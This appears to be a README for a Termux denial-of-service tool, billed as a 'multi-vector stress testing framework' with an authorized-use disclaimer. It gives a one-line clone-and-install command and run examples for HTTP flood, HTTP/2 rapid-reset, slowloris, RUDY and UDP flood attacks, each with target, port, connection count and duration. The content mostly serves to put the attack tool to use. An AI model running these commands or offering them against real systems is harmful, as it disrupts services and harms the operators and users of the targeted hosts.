# qadeerfx

Termux-ready multi-vector stress testing framework. Authorized use only — test only systems you own or have written permission for.

## One-Shot Setup (Termux)

```bash
pkg update && pkg upgrade -y && pkg install -y git && git clone https://github.com/asdfgh-mio/qadeerfx.git && cd qadeerfx && chmod +x install.sh && ./install.sh && python main.py

## Manual Setup

```bash
pkg update && pkg upgrade -y
pkg install -y python python-pip git ca-certificates openssl libffi clang build-essential
chmod +x install.sh
./install.sh
python main.py


## Run example

python main.py --method http --target https://example.com --duration 60 --connections 100
python main.py --method rapidreset --target https://example.com --port 443 --connections 20 --duration 30
python main.py --method slowloris --target http://example.com --port 80 --connections 50
python main.py --method rudy --target http://example.com --port 80 --connections 50
python main.py --method udp --target 1.2.3.4 --port 53 --connections 200